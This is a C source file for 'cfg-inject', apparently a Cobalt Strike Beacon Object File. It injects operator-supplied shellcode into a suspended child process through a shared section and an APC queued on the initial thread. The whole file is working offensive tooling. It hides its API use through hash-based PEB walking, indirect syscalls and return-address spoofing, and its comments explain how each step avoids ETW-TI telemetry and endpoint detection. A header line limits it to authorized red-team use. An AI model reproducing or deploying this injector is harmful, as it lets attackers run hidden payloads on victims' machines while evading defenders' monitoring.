/*
 * cfg-inject -- shared-section injection into a suspended child with
 *               an APC on its initial thread.
 *
 * Primitive chain read statically and tested on Windows 11 Build 26300:
 *
 *   1. PROC_THREAD_ATTRIBUTE_TRUSTED_APP (attribute number 29,
 *      value 0x0002001D) -- an attribute that WinBase.h defines but
 *      Microsoft Learn does not describe.  kernelbase reads only the
 *      first byte of its value; bits 8-31 are never read.  With the
 *      value this tool passes that byte is zero, so kernelbase passes
 *      nothing for the attribute and NtCreateUserProcess never receives
 *      it.  The attribute enables nothing and is not needed; its only
 *      effect is that its presence makes CreateProcessInternalW skip a
 *      block of post-creation code.
 *
 *   2. Pagefile-backed shared section with RW local / RX remote views.
 *      Strict W^X: no page is ever simultaneously writable + executable.
 *      Makes none of the calls that produce ALLOCVM_REMOTE,
 *      WRITEVM_REMOTE or PROTECTEXECVM.
 *
 *   3. Cross-process CFG call target registration via the Win32
 *      SetProcessValidCallTargets wrapper.  Marks offset 0 of the
 *      remote view valid; that offset is already a valid Control Flow
 *      Guard target by default, so this registration is not needed.
 *
 *   4. APC delivery on the initial suspended thread -- fires before
 *      the entry point, no SetContextThread or CreateRemoteThread.
 *
 * Args (operator):
 *   1. z-packed string: target exe path  (e.g. C:\Windows\System32\notepad.exe)
 *   2. b-packed binary: raw x64 shellcode
 *
 * x64 only.  Authorized red-team / security-research use only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

/* Pull NTSTATUS definition. */
#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Win32 API function-pointer typedefs (resolved via PEB walk + hash)
 * ====================================================================== */

typedef BOOL (WINAPI *FN_CreateProcessW)(
    LPCWSTR, LPWSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES,
    BOOL, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION);

typedef BOOL (WINAPI *FN_InitAttrList)(PVOID, DWORD, DWORD, PSIZE_T);
typedef BOOL (WINAPI *FN_UpdateAttr)(PVOID, DWORD, DWORD_PTR, PVOID, SIZE_T, PVOID, PSIZE_T);
typedef void (WINAPI *FN_DeleteAttrList)(PVOID);
typedef BOOL (WINAPI *FN_SetCfgTargets)(HANDLE, PVOID, SIZE_T, ULONG, PVOID);

/* ======================================================================
 * Heap helpers -- resolved at runtime, zero string residue.
 * Uses ntdll RtlAllocateHeap / RtlFreeHeap to avoid KERNEL32$ imports.
 * ====================================================================== */

typedef HANDLE (WINAPI *FN_GetProcessHeap)(void);
typedef PVOID  (WINAPI *FN_RtlAllocateHeap)(PVOID, ULONG, SIZE_T);
typedef BOOL   (WINAPI *FN_RtlFreeHeap)(PVOID, ULONG, PVOID);

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * Constants
 * ====================================================================== */

/* PROC_THREAD_ATTRIBUTE_TRUSTED_APP, attribute number 29.  Defined in
 * WinBase.h, not described on Microsoft Learn. */
#define ATTR_COMPONENT_FILTER   0x0002001Du

/* Attribute 29 value.  kernelbase reads only the first byte of it;
 * here that byte is zero, so the kernel never receives the attribute. */
#define CF_FILTER_VALUE         0x00000100u

/* Section and mapping constants. */
#define SECTION_SIZE            0x10000u  /* 64 KB (allocation granularity) */
#define SEC_MAP_RWX             (SECTION_MAP_WRITE | SECTION_MAP_READ | SECTION_MAP_EXECUTE)

#ifndef SEC_COMMIT
#define SEC_COMMIT              0x08000000u
#endif

#ifndef EXTENDED_STARTUPINFO_PRESENT
#define EXTENDED_STARTUPINFO_PRESENT 0x00080000u
#endif

/* CFG call target registration. */
#define CFG_TARGET_VALID        0x00000001u

typedef struct {
    ULONG_PTR Offset;
    ULONG_PTR Flags;
} CFG_TARGET_INFO;

/* STARTUPINFOEXW -- use our own type to avoid header version issues. */
typedef struct {
    STARTUPINFOW si;
    PVOID        lpAttrList;
} SIEXW;

/* Non-zero global -- stability rule 1.  Volatile for cli4bofs EAX. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency)
 * ====================================================================== */

/* Byte-by-byte copy -- prevents compiler from emitting memcpy call. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero fill. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    /* ---- Null-args guard (must precede all logic) ------------------- */
    if (!args || len < 4) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Local variables -------------------------------------------- */
    datap               parser;
    char               *targetA   = NULL;
    char               *shellcode = NULL;
    int                 scLen     = 0;
    int                 targetLen = 0;

    PVOID               ntdll_base = NULL;
    PVOID               k32_base   = NULL;
    PVOID               kb_base    = NULL;

    /* Syscall entries */
    SC_ENTRY            sc_NtCreateSection;
    SC_ENTRY            sc_NtMapViewOfSection;
    SC_ENTRY            sc_NtUnmapViewOfSection;
    SC_ENTRY            sc_NtQueueApcThread;
    SC_ENTRY            sc_NtResumeThread;
    SC_ENTRY            sc_NtTerminateProcess;
    SC_ENTRY            sc_NtClose;

    /* Win32 function pointers */
    FN_CreateProcessW   pCreateProcessW  = NULL;
    FN_InitAttrList     pInitAttrList    = NULL;
    FN_UpdateAttr       pUpdateAttr      = NULL;
    FN_DeleteAttrList   pDeleteAttrList  = NULL;
    FN_SetCfgTargets    pSetCfgTargets   = NULL;

    /* Heap helpers (resolved at runtime, no DFR symbols) */
    FN_GetProcessHeap      pGetProcessHeap  = NULL;
    FN_RtlAllocateHeap     pRtlAllocateHeap = NULL;
    FN_RtlFreeHeap         pRtlFreeHeap     = NULL;

    HANDLE              heap      = NULL;
    HANDLE              hSection  = NULL;
    PVOID               localView = NULL;
    PVOID               remoteView = NULL;
    SIZE_T              viewSize  = 0;
    LARGE_INTEGER       secSize;
    NTSTATUS            st;
    ULONG               prevSusp;
    int                 i;

    /* Process creation */
    SIEXW               siex;
    PROCESS_INFORMATION pi;
    wchar_t             targetW[260];
    SIZE_T              attrSize = 0;
    PVOID               attrList = NULL;
    DWORD               cfValue  = CF_FILTER_VALUE;

    /* CFG registration */
    CFG_TARGET_INFO     cfgInfo;

    /* Flags for cleanup tracking */
    int                 childCreated = 0;

    /* ---- Module resolution (PEB walk, zero strings) ----------------- */
    ntdll_base = resolve_module(H_NTDLL_DLL);
    k32_base   = resolve_module(H_KERNEL32_DLL);
    kb_base    = resolve_module(H_KERNELBASE_DLL);
    if (!ntdll_base || !k32_base || !kb_base) {
        BeaconPrintf(CALLBACK_ERROR, "module resolve failed");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ----------------- */
    if (!sc_resolve(ntdll_base, H_NtCreateSection,      &sc_NtCreateSection)      ||
        !sc_resolve(ntdll_base, H_NtMapViewOfSection,    &sc_NtMapViewOfSection)    ||
        !sc_resolve(ntdll_base, H_NtUnmapViewOfSection,  &sc_NtUnmapViewOfSection)  ||
        !sc_resolve(ntdll_base, H_NtQueueApcThread,      &sc_NtQueueApcThread)      ||
        !sc_resolve(ntdll_base, H_NtResumeThread,        &sc_NtResumeThread)        ||
        !sc_resolve(ntdll_base, H_NtTerminateProcess,    &sc_NtTerminateProcess)    ||
        !sc_resolve(ntdll_base, H_NtClose,               &sc_NtClose)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget ------------------------------------ */
    if (!sc_init_gadget(ntdll_base)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget not found");
        g_init = 0; return;
    }

    /* ---- Return-address spoofing init ------------------------------- */
    init_spoof(sc_NtClose.fn_addr);

    /* ---- Win32 API resolution (hash only, no strings) ----------------
     * Modern Windows forwards many kernel32 exports to kernelbase.
     * Try kernelbase first (actual implementation), fall back to kernel32. */

#define _W32(type, dst, hash) do { \
    dst = (type)resolve_export(kb_base, hash); \
    if (!dst) dst = (type)resolve_export(k32_base, hash); \
} while(0)

    _W32(FN_CreateProcessW,  pCreateProcessW,  H_CreateProcessW);
    _W32(FN_InitAttrList,    pInitAttrList,     H_InitializeProcThreadAttributeList);
    _W32(FN_UpdateAttr,      pUpdateAttr,       H_UpdateProcThreadAttribute);
    _W32(FN_DeleteAttrList,  pDeleteAttrList,   H_DeleteProcThreadAttributeList);
    _W32(FN_SetCfgTargets,   pSetCfgTargets,    H_SetProcessValidCallTargets);

#undef _W32

    if (!pCreateProcessW || !pInitAttrList || !pUpdateAttr ||
        !pDeleteAttrList || !pSetCfgTargets) {
        BeaconPrintf(CALLBACK_ERROR, "Win32 resolve failed");
        g_init = 0; return;
    }

    /* ---- Heap helpers (ntdll + kernel32, no DFR strings) ------------ */
    pGetProcessHeap  = (FN_GetProcessHeap)resolve_export(k32_base, H_GetProcessHeap);
    pRtlAllocateHeap = (FN_RtlAllocateHeap)resolve_export(ntdll_base, H_RtlAllocateHeap);
    pRtlFreeHeap     = (FN_RtlFreeHeap)resolve_export(ntdll_base, H_RtlFreeHeap);
    if (!pGetProcessHeap || !pRtlAllocateHeap || !pRtlFreeHeap) {
        BeaconPrintf(CALLBACK_ERROR, "heap resolve failed");
        g_init = 0; return;
    }

    /* ---- Parse operator arguments ----------------------------------- */
    BeaconDataParse(&parser, args, len);
    targetA   = BeaconDataExtract(&parser, &targetLen);
    shellcode = BeaconDataExtract(&parser, &scLen);

    if (!targetA || !shellcode || scLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "bad args");
        g_init = 0; return;
    }
    if ((SIZE_T)scLen > SECTION_SIZE) {
        BeaconPrintf(CALLBACK_ERROR, "payload too large: %d", scLen);
        g_init = 0; return;
    }

    /* ANSI -> wide (manual, no MultiByteToWideChar DFR) */
    for (i = 0; i < targetLen && i < 259; i++)
        targetW[i] = (wchar_t)(unsigned char)targetA[i];
    targetW[i] = L'\0';

    heap = pGetProcessHeap();
    if (!heap) {
        BeaconPrintf(CALLBACK_ERROR, "heap unavailable");
        g_init = 0; return;
    }

    /* ==================================================================
     * Step 1: Create the suspended child with attribute 29 (CREATE_SUSPENDED)
     *
     * Attribute 29 (PROC_THREAD_ATTRIBUTE_TRUSTED_APP) enables nothing
     * here: the first byte of its value is zero, so kernelbase passes
     * nothing for it to the kernel.  Its only effect is that its
     * presence makes CreateProcessInternalW skip a block of
     * post-creation code.  Steps 2 to 6 use only the child's handles
     * and do not depend on it.
     * ================================================================== */

    /* Query required size for attribute list (1 attribute). */
    pInitAttrList(NULL, 1, 0, &attrSize);
    if (attrSize == 0) {
        BeaconPrintf(CALLBACK_ERROR, "attr size query failed");
        g_init = 0; return;
    }

    attrList = pRtlAllocateHeap(heap, HEAP_ZERO_MEMORY, attrSize);
    if (!attrList) {
        BeaconPrintf(CALLBACK_ERROR, "attr alloc failed");
        g_init = 0; return;
    }

    if (!pInitAttrList(attrList, 1, 0, &attrSize)) {
        BeaconPrintf(CALLBACK_ERROR, "attr init failed");
        goto fail_attr;
    }

    if (!pUpdateAttr(attrList, 0, (DWORD_PTR)ATTR_COMPONENT_FILTER,
                     &cfValue, sizeof(cfValue), NULL, NULL)) {
        BeaconPrintf(CALLBACK_ERROR, "attr update failed");
        goto fail_attr;
    }

    bof_zero((volatile BYTE *)&siex, sizeof(siex));
    siex.si.cb         = sizeof(siex);
    siex.lpAttrList    = attrList;

    bof_zero((volatile BYTE *)&pi, sizeof(pi));

    if (!pCreateProcessW(targetW, NULL, NULL, NULL, FALSE,
                         CREATE_SUSPENDED | CREATE_NO_WINDOW | EXTENDED_STARTUPINFO_PRESENT,
                         NULL, NULL, (LPSTARTUPINFOW)&siex, &pi)) {
#ifdef VERBOSE
        BeaconPrintf(CALLBACK_ERROR, "create failed");
#else
        BeaconPrintf(CALLBACK_ERROR, "c1 failed");
#endif
        goto fail_attr;
    }
    childCreated = 1;

    /* ==================================================================
     * Step 2: Create pagefile-backed section
     *
     * MaximumProtection = PAGE_EXECUTE_READWRITE to support both RW
     * (local write) and RX (remote execute) views.  No single page is
     * ever simultaneously W+X (strict W^X).
     *
     * OPSEC: NtCreateSection produces no ETW-TI event for the section
     * creation.  The PAGE_EXECUTE_READWRITE (0x40) MaximumProtection is
     * still an observable signal through section-create logging or a
     * handle snapshot.  It is architecturally required for the dual-view
     * pattern (RW local + RX remote cannot be achieved with
     * PAGE_EXECUTE_READ alone as MaximumProtection).  The trade-off is
     * accepted: view-level W^X is maintained, and the alternative
     * (ALLOCVM_REMOTE + WRITEVM_REMOTE) produces strictly more
     * detectable ETW-TI events.
     * ================================================================== */

    secSize.QuadPart = SECTION_SIZE;
    st = ISYSCALL7(&sc_NtCreateSection,
                   &hSection,
                   SEC_MAP_RWX,                 /* DesiredAccess           */
                   NULL,                        /* ObjectAttributes        */
                   &secSize,                    /* MaximumSize             */
                   PAGE_EXECUTE_READWRITE,      /* SectionPageProtection   */
                   SEC_COMMIT,                  /* AllocationAttributes    */
                   NULL);                       /* FileHandle (pagefile)   */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "s1: 0x%08lx", (unsigned long)st);
        goto fail_child;
    }

    /* ==================================================================
     * Step 3: Map RW view locally and write shellcode
     * ================================================================== */

    localView = NULL;
    viewSize  = SECTION_SIZE;
    st = ISYSCALL10(&sc_NtMapViewOfSection,
                    hSection,
                    (HANDLE)(LONG_PTR)-1,       /* NtCurrentProcess()      */
                    &localView,
                    0,                          /* ZeroBits                */
                    0,                          /* CommitSize              */
                    NULL,                       /* SectionOffset           */
                    &viewSize,
                    1,                          /* ViewShare               */
                    0,                          /* AllocationType          */
                    PAGE_READWRITE);            /* Win32Protect            */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "m1: 0x%08lx", (unsigned long)st);
        goto fail_section;
    }

    /* Write shellcode into the local RW view. */
    bof_cpy((volatile BYTE *)localView, (const BYTE *)shellcode, (SIZE_T)scLen);

    /* ==================================================================
     * Step 4: Unmap local RW view (W^X: destroy writable mapping first)
     * ================================================================== */

    st = ISYSCALL2(&sc_NtUnmapViewOfSection,
                   (HANDLE)(LONG_PTR)-1,        /* NtCurrentProcess()     */
                   localView);
    localView = NULL;
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "u1: 0x%08lx", (unsigned long)st);
        goto fail_section;
    }

    /* ==================================================================
     * Step 5: Map RX view into child process
     * ================================================================== */

    remoteView = NULL;
    viewSize   = SECTION_SIZE;
    st = ISYSCALL10(&sc_NtMapViewOfSection,
                    hSection,
                    pi.hProcess,                /* child process           */
                    &remoteView,
                    0,                          /* ZeroBits                */
                    0,                          /* CommitSize              */
                    NULL,                       /* SectionOffset           */
                    &viewSize,
                    1,                          /* ViewShare               */
                    0,                          /* AllocationType          */
                    PAGE_EXECUTE_READ);         /* Win32Protect (RX only)  */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "m2: 0x%08lx", (unsigned long)st);
        goto fail_section;
    }

    /* ==================================================================
     * Step 6: Register CFG call target in child
     *
     * Marks offset 0 of the mapped section as a valid CFG target.
     * This registration is not needed: the executable view is already
     * a valid CFG target by default, so the APC entry passes the CFG
     * check with or without the call.  Best effort, result ignored.
     * ================================================================== */

    cfgInfo.Offset = 0;
    cfgInfo.Flags  = CFG_TARGET_VALID;
    /* Best-effort: failure is non-fatal. */
    pSetCfgTargets(pi.hProcess, remoteView, viewSize, 1, &cfgInfo);

    /* ==================================================================
     * Step 7: Queue APC on initial suspended thread
     *
     * The initial thread processes queued APCs before its start
     * routine when resumed.  No SetContextThread / CreateRemoteThread.
     * ================================================================== */

    st = ISYSCALL5(&sc_NtQueueApcThread,
                   pi.hThread,
                   remoteView,                  /* APC routine address     */
                   NULL, NULL, NULL);           /* APC arguments (unused)  */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "qa: 0x%08lx", (unsigned long)st);
        goto fail_section;
    }

    /* ==================================================================
     * Step 8: Resume thread -- APC delivers, shellcode executes
     * ================================================================== */

    st = ISYSCALL2(&sc_NtResumeThread, pi.hThread, &prevSusp);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "rt: 0x%08lx", (unsigned long)st);
        goto fail_section;
    }

    /* ---- Success ---------------------------------------------------- */
    BeaconPrintf(CALLBACK_OUTPUT, "OK PID %lu", (unsigned long)pi.dwProcessId);

    /* Close section handle (mapping persists). */
    ISYSCALL1(&sc_NtClose, hSection);
    /* Close child handles. */
    ISYSCALL1(&sc_NtClose, pi.hThread);
    ISYSCALL1(&sc_NtClose, pi.hProcess);
    /* Free attribute list. */
    pDeleteAttrList(attrList);
    pRtlFreeHeap(heap, 0, attrList);
    g_init = 0;
    return;

    /* ---- Cleanup paths ---------------------------------------------- */

fail_section:
    if (localView)
        ISYSCALL2(&sc_NtUnmapViewOfSection, (HANDLE)(LONG_PTR)-1, localView);
    if (hSection)
        ISYSCALL1(&sc_NtClose, hSection);

fail_child:
    if (childCreated) {
        ISYSCALL2(&sc_NtTerminateProcess, pi.hProcess, 1);
        ISYSCALL1(&sc_NtClose, pi.hThread);
        ISYSCALL1(&sc_NtClose, pi.hProcess);
    }

fail_attr:
    if (attrList) {
        pDeleteAttrList(attrList);
        pRtlFreeHeap(heap, 0, attrList);
    }
    g_init = 0;

#endif /* _WIN64 */
}
